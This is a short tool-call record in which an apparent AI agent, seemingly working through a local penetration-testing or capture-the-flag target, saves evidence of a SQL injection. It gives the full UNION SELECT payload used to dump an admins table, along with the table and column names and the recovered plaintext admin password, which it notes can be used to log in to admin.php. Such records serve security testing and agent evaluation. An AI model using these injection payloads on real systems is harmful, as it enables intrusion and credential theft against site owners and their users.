# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"主体：http://127.0.0.1:32874/index.php（category 注入点）。动作：UNION 注入 dump：UNION SELECT 1,group_concat(id,0x3a,username,0x3a,password),3,4,5,6,7 FROM admins-- -。观测：回显 \"1:admin:ONEverySecurePassword123!\"；当前库表为 admins,comments,posts；admins 列 id,username,password。控制含义：获得 admin 明文凭据 admin / ONEverySecurePassword123!，可用于 admin.php 登录。","evidence_id":"admins-table-dumped","identifier":"save_admin_creds"}
```

